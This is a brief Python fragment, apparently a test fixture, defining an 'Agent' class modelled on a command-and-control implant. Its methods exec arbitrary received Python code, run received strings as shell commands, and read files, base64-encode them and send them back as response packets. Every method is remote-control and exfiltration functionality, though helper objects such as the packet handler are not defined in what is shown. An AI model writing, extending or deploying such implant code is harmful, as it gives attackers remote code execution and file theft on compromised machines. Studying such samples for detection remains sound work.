import base64
import subprocess
staging_key = 'fixture'

class Agent:
    def dynamic_code_execute_wait_nosave(self, data, result_id):
        code_obj = compile(data, '<string>', 'exec')
        exec(code_obj, globals())
        return 'error executing TASK_PYTHON_CMD_WAIT'

    def shell(self, data, result_id):
        result_data = subprocess.Popen(data, shell=True).communicate()
        return self.packet_handler.build_response_packet(40, result_data, result_id)

    def file(self, filePath, offset, result_id):
        encodedPart = self.get_file_part(filePath, offset=offset, base64=False)
        partData = base64.b64encode(encodedPart)
        self.packet_handler.send_message(self.packet_handler.build_response_packet(41, partData, result_id))
